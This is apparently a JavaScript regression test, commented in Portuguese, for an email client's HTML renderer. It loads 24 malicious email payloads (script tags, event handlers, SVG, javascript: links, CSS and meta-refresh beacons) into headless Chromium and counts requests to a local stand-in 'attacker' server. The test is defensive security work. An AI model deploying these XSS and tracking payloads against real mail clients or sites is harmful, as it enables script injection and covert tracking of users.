// Teste de regressão do leitor de HTML (ISC-20/21/22/25): carrega 24 emails maliciosos no
// renderizador real (corpoHTML), com e sem imagens liberadas, e conta o que chega a um
// servidor "atacante" em 127.0.0.1:8798. Esperado: sem liberar, nada; liberado, só imagens.
// Uso: um painel de teste rodando em 127.0.0.1:8799 (HOME e SELO_DIR temporários, com um
// arquivo de credenciais qualquer), Chromium instalado, e então: node testes/html-malicioso.mjs
// Carrega HTML malicioso no renderizador real do Selo (corpoHTML) e conta o que chega ao "atacante".
import http from "node:http";
import { spawn } from "node:child_process";
const X = "http://127.0.0.1:8798";
const hits = [];
const srv = http.createServer((q, r) => { hits.push(q.url); r.writeHead(200, {"Content-Type": "image/png"}); r.end(); }).listen(8798);
const P = (n, h) => [n, h];
const payloads = [
  P("script", `<script>fetch("${X}/script")</script>`),
  P("img-onerror", `<img src=x onerror="fetch('${X}/onerror')">`),
  P("img-remota", `<img src="${X}/img-remota.png">`),
  P("img-protocolo-relativo", `<img src="//127.0.0.1:8798/img-rel.png">`),
  P("css-inline", `<div style="background:url(${X}/css-inline)">x</div>`),
  P("style-bloco", `<style>body{background:url(${X}/style-bloco)}</style>`),
  P("style-import", `<style>@import url(${X}/style-import);</style>`),
  P("link-css", `<link rel=stylesheet href="${X}/link-css">`),
  P("link-prefetch", `<link rel=prefetch href="${X}/prefetch">`),
  P("iframe", `<iframe src="${X}/iframe"></iframe>`),
  P("object", `<object data="${X}/object"></object>`),
  P("embed", `<embed src="${X}/embed">`),
  P("svg-script", `<svg><script>fetch("${X}/svg-script")</script></svg>`),
  P("svg-onload", `<svg onload="fetch('${X}/svg-onload')"></svg>`),
  P("svg-image", `<svg><image href="${X}/svg-image"/></svg>`),
  P("meta-refresh", `<meta http-equiv="refresh" content="0;url=${X}/meta-refresh">`),
  P("base-href", `<base href="${X}/base/"><img src="rel.png">`),
  P("video-poster", `<video poster="${X}/poster"></video><audio src="${X}/audio" autoplay></audio>`),
  P("srcset", `<img srcset="${X}/srcset 1x"><picture><source srcset="${X}/picture-source"><img></picture>`),
  P("body-background", `<table background="${X}/table-bg"><tr><td background="${X}/td-bg">x</td></tr></table>`),
  P("input-image", `<form action="${X}/form"><input type=image src="${X}/input-image"><button>ok</button></form>`),
  P("font-face", `<style>@font-face{font-family:f;src:url(${X}/font)}body{font-family:f}</style>`),
  P("details-ontoggle", `<details open ontoggle="fetch('${X}/ontoggle')"><summary>x</summary></details>`),
  P("js-href", `<a id=js href="javascript:fetch('${X}/js-href')">clique</a>`),
];
const espera = ms => new Promise(r => setTimeout(r, ms));
const chrome = spawn("chromium", ["--headless=new","--disable-gpu","--no-sandbox","--remote-debugging-port=9334","about:blank"], {stdio:"ignore"});
let alvo; for (let i = 0; i < 50 && !alvo; i++) { await espera(200); try { alvo = (await (await fetch("http://127.0.0.1:9334/json")).json()).find(t => t.type === "page"); } catch {} }
const ws = new WebSocket(alvo.webSocketDebuggerUrl); await new Promise(r => ws.onopen = r);
let id = 0; const pend = {}; ws.onmessage = m => { const d = JSON.parse(m.data); if (d.id && pend[d.id]) { pend[d.id](d); delete pend[d.id]; } };
const cmd = (method, params = {}) => new Promise(r => { const i = ++id; pend[i] = r; ws.send(JSON.stringify({ id: i, method, params })); });
const avaliar = async js => (await cmd("Runtime.evaluate", { expression: js, awaitPromise: true, returnByValue: true })).result.result;
await cmd("Page.navigate", { url: "http://127.0.0.1:8799/" }); await espera(2500);
const resultado = {};
for (const liberado of [false, true]) {
  for (const [nome, html] of payloads) {
    hits.length = 0;
    const de = "atacante@exemplo.com", gmid = nome + liberado;
    await avaliar(`(()=>{IMG_SEMPRE.clear();${liberado ? `IMG_SEMPRE.add(${JSON.stringify(de)})` : ""};
      document.querySelectorAll(".teste-xss").forEach(e=>e.remove());
      const box=corpoHTML({html:${JSON.stringify("<p>oi</p>" + html)},de:${JSON.stringify(de)},gmid:${JSON.stringify(gmid)}});
      box.classList.add("teste-xss");document.body.append(box)})()`);
    await espera(1200);
    // tenta clicar no link javascript: dentro do iframe
    if (nome === "js-href") await avaliar(`(()=>{const f=document.querySelector(".teste-xss iframe");const a=f&&f.contentDocument&&f.contentDocument.getElementById("js");if(a)a.click()})()`);
    await espera(600);
    const titulo = (await avaliar(`(()=>{const f=document.querySelector(".teste-xss iframe");return f&&f.contentDocument&&f.contentDocument.body?f.contentDocument.body.textContent.includes("oi"):false})()`)).value;
    resultado[(liberado ? "liberado " : "bloqueado ") + nome] = { hits: [...hits], titulo };
  }
}
for (const [k, v] of Object.entries(resultado)) console.log(k.padEnd(34), (v.titulo ? "texto ok " : "SEM TEXTO "), v.hits.length ? "PEDIU " + v.hits.join(" ") : "nada");
// falha: texto sumiu, algo pediu rede sem liberar, ou algo que não é imagem pediu rede liberado
const IMAGENS = ["img-remota", "img-protocolo-relativo", "css-inline", "style-bloco", "body-background"];
const falhas = Object.entries(resultado).filter(([k, v]) =>
  !v.titulo || (v.hits.length && (k.startsWith("bloqueado") || !IMAGENS.includes(k.split(" ")[1]))));
console.log(falhas.length ? `FALHOU: ${falhas.map(f => f[0]).join(", ")}` : `ok: ${Object.keys(resultado).length} casos`);
ws.close(); chrome.kill(); srv.close(); process.exit(falhas.length ? 1 : 0);
